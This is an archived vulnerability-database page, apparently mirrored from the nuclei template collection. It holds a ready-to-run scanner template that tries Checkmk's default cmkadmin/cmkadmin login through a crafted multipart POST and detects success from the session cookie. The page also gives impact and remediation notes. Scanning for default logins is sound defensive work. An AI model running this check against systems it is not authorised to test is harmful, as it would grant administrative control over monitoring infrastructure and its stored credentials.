---
title: 'checkmk-default-login: Checkmk - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Checkmk
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/checkmk-default-login.yaml
biupoc_url: https://poc.biu.life/ti/PyQZU0A2-XohI5NO07XATH5H-J0pQhur1yl6UEb_dfbnCX4E4S-ru9yPSd42Hi-udlBF1hUOJyJ-1qo
references:
- https://pentest-tools.com/vulnerabilities-exploits/checkmk-default-login_29127
- https://s4e.io/tools/checkmk-default-login-scanner
- https://accesschecker.net/en/brand/checkmk
- https://cve.imfht.com/poc_detail/b183ee9f8a51b99292eb77ac30060f39a75eaaf2
- https://forum.checkmk.com/t/cannot-log-in-to-web-interface-no-default-password-shown-password-reset-has-no-effect/54814
- https://docs.checkmk.com/latest/en/intro_setup.html
- https://checkmk.com/werk/7643
- https://forum.checkmk.com/t/checkmk-2-2-cant-log-in-as-cmkadmin-password-reset-not-working-user-not-locked/44342
---

# checkmk-default-login: Checkmk - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PyQZU0A2-XohI5NO07XATH5H-J0pQhur1yl6UEb_dfbnCX4E4S-ru9yPSd42Hi-udlBF1hUOJyJ-1qo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Checkmk
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Checkmk monitoring instance is accessible with default credentials (cmkadmin/cmkadmin). This provides full administrative access to the monitoring platform, including the ability to view all monitored hosts, execute commands on agents, and access stored credentials.

## PoC

```yaml
id: checkmk-default-login

info:
  name: Checkmk - Default Login
  author: 0xBassia
  severity: high
  description: |
    Checkmk monitoring instance is accessible with default credentials (cmkadmin/cmkadmin). This provides full administrative access to the monitoring platform, including the ability to view all monitored hosts, execute commands on agents, and access stored credentials.
  impact: |
    An attacker with admin access to Checkmk can view the entire monitored infrastructure, access stored SNMP community strings and SSH credentials, execute commands on monitored hosts via the agent, and gain visibility into the organization's network topology.
  remediation: |
    Change the default cmkadmin password immediately after installation using 'cmk-passwd cmkadmin' or through the web interface.
  reference:
    - https://docs.checkmk.com/latest/en/intro_setup.html
    - https://docs.checkmk.com/latest/en/wato_user.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
    cvss-score: 9.1
    cwe-id: CWE-798
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.title:"Check_MK"
  tags: default-login,checkmk,monitoring

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    redirects: true
    max-redirects: 5

    extractors:
      - type: regex
        part: header
        group: 1
        name: endpoint
        regex:
          - 'Location:\s(.*)\?'
        internal: true

  - raw:
      - |
        POST {{endpoint}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary0FYqMzKWywSgTEcE

        ------WebKitFormBoundary0FYqMzKWywSgTEcE
        Content-Disposition: form-data; name="filled_in"

        login
        ------WebKitFormBoundary0FYqMzKWywSgTEcE
        Content-Disposition: form-data; name="_login"

        1
        ------WebKitFormBoundary0FYqMzKWywSgTEcE
        Content-Disposition: form-data; name="_origtarget"

        index.py
        ------WebKitFormBoundary0FYqMzKWywSgTEcE
        Content-Disposition: form-data; name="_username"

        cmkadmin
        ------WebKitFormBoundary0FYqMzKWywSgTEcE
        Content-Disposition: form-data; name="_password"

        cmkadmin
        ------WebKitFormBoundary0FYqMzKWywSgTEcE
        Content-Disposition: form-data; name="_login"

        Login
        ------WebKitFormBoundary0FYqMzKWywSgTEcE--

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 302'
          - 'contains_all(to_lower(header), "set-cookie", "auth_", "index.py")'
        condition: and
# digest: 4a0a00473045022100e1180e8ec5da32883655719ec9b6c8fdcd5f8726028fc7d6512cb116dfe8c471022056625e9916b248931bd7a69623fe6e4720f9719d85525e173b9dc0cb3534d800:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_checkmk-default-login-checkmk-default-login.yaml`](../../pocs/2026/2026_checkmk-default-login-checkmk-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/checkmk-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/checkmk-default-login_29127
- https://s4e.io/tools/checkmk-default-login-scanner
- https://accesschecker.net/en/brand/checkmk
- https://cve.imfht.com/poc_detail/b183ee9f8a51b99292eb77ac30060f39a75eaaf2
- https://forum.checkmk.com/t/cannot-log-in-to-web-interface-no-default-password-shown-password-reset-has-no-effect/54814
- https://docs.checkmk.com/latest/en/intro_setup.html
- https://checkmk.com/werk/7643
- https://forum.checkmk.com/t/checkmk-2-2-cant-log-in-as-cmkadmin-password-reset-not-working-user-not-locked/44342
